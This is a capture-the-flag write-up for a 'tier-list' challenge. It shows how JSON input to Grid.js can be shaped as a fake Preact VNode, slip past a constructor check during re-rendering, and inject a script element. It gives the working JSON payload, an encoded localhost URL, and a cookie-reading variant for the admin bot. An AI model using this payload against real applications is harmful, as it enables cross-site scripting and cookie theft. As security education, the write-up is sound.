# tier-list

JSON user input flows into Grid.js's row data. We can try to edit the sample data to attempt HTML injection, either in the `rank` or one of the `items` values:

```json
{
  "title": "test",
  "rows": [
    {
      "rank": "<u>1",
      "items": [
        "<u>2"
      ]
    }
  ]
}
```

Unfortunately, this renders the `<u>` strings literally, so they are properly escaped. 

In the source, `gridjs.h()` is used to render some `<span class="tier-item">` HTML which does work:

```js
const rows = data.rows.map(({ rank, items }) => [
  rank,
  items.map((item) => gridjs.h("span", { className: "tier-item" }, item))
]);
```

The `rank` we input is at the same level as these HTML-enabled rows. Nowhere does the code define what rows are HTML. So how does Grid.js know when to treat it as such?

Logging the result of `gridjs.h("span", {}, "test")` gives a plain object:

```js
{type: 'span', props: {…}, key: undefined, ref: undefined, __k: null, …}
```

We have JSON input, so what if we just stringify it and put that as our rank? It allows creating any element with attributes and children. Let's create `<script>alert(origin)</script>`:

```js
> JSON.stringify(gridjs.h("script", {}, "alert(origin)"))
< '{"type":"script","props":{"children":"alert(origin)"},"__k":null,"__":null,"__b":0,"__e":null,"__c":null,"__h":null,"__v":100}'
```

Inputting this in place of our `"<u>1"` from earlier, the rank tile becomes blank, no script executes, and checking the HTML it is empty. The `h()` function actually does a bit more behind the scenes, making it so we can't easily copy its output. If you look into the library, you'll encounter it uses [Preact](https://github.com/preactjs/preact) for creating and managing these HTML element.

Looking at its history, you may come across [GHSA-36hm-qxxp-pg3m](https://github.com/preactjs/preact/security/advisories/GHSA-36hm-qxxp-pg3m), a "JSON VNode Injection" which is pretty much exactly what we are trying. Grid.js uses 10.11.3 which is not in the affected version range, but only because it's *too old*. The details mention a "regression", so it may have been vulnerable in an older version (like ours).

The reason our JSON copy doesn't work is [this line](https://github.com/preactjs/preact/blob/10.11.3/src/diff/index.js#L39-L41):

```js
// When passing through createElement it assigns the object
// constructor as undefined. This to prevent JSON-injection.
if (newVNode.constructor !== undefined) return null;
```

It requires `.constructor` to be exactly `undefined`, but with JSON that is not a value we can set (only `null`). If we don't set it, it will be inherited from the JavaScript prototype and also not be undefined. Still, Preact stores the node internally, it just doesn't render it.

Now the trick is that during *re-rendering* of an element, `createVNode()` is called on our fake VNode, 

https://github.com/preactjs/preact/blob/10.11.3/src/diff/children.js#L77-L88

```js
if (childVNode._depth > 0) {
  // VNode is already in use, clone it. This can happen in the following
  // scenario:
  //   const reuse = <div />
  //   <div>{reuse}<span />{reuse}</div>
  childVNode = newParentVNode._children[i] = createVNode(
    childVNode.type,
    childVNode.props,
    childVNode.key,
    childVNode.ref ? childVNode.ref : null,
    childVNode._original
  );
}
```

And this function *doesn't* check the constructor ([fixed in latest version](https://github.com/preactjs/preact/commit/1870b9e02ba04a8820e3cc3a1ca3ba55d8fc5c94)), rather, it fixes it for us!

https://github.com/preactjs/preact/blob/10.11.3/src/create-element.js#L74

```js
export function createVNode(type, props, key, ref, original) {
	const vnode = {
    type,
		props,
    ...
		constructor: undefined,
		_original: original == null ? ++vnodeId : original
    ...
  }
  ...
  return vnode;
}
```

The only reason our naive attempt was not triggering the XSS yet is because Preact compares the `__v` properties (mapped to `_original` in the unminified source) of the before & after VNodes. In the JSON we gave it a value of `100`. `createVNode` copied it and so the `===` passes, and only properties are copied (no re-render):

https://github.com/preactjs/preact/blob/10.11.3/src/diff/index.js#L252-L258

```js
if (
  excessDomChildren == null &&
  newVNode._original === oldVNode._original
) {
  newVNode._children = oldVNode._children;
  newVNode._dom = oldVNode._dom;
} else {
  newVNode._dom = diffElementNodes(...)
```

But if we simply don't define a `__v`, `createVNode()` will see it is `== null` and set it to `++vnodeId`. Now the comparison for `newVNode._original === oldVNode._original` fails, and the vulnerable `diffElementNodes()` triggers.

So, the final solution is to just use our previous naive payload but without any of the internal metadata:

```js
{
  "title": "XSS",
  "rows": [{
    "rank": {
      "type": "script",
      "props": {
        "children": "alert(origin)"
      }
    },
    "items": []
  }]
}
```

On the page, this successfully triggers XSS:

<http://localhost:8000/?data=%7B%22title%22%3A+%22XSS%22%2C+%22rows%22%3A+%5B%7B%22rank%22%3A+%7B%22type%22%3A+%22script%22%2C+%22props%22%3A+%7B%22children%22%3A+%22alert%28origin%29%22%7D%7D%2C+%22items%22%3A+%5B%5D%7D%5D%7D>

Replace the payload with `console.log(document.cookie)` and submit the URL to the bot to get the flag.
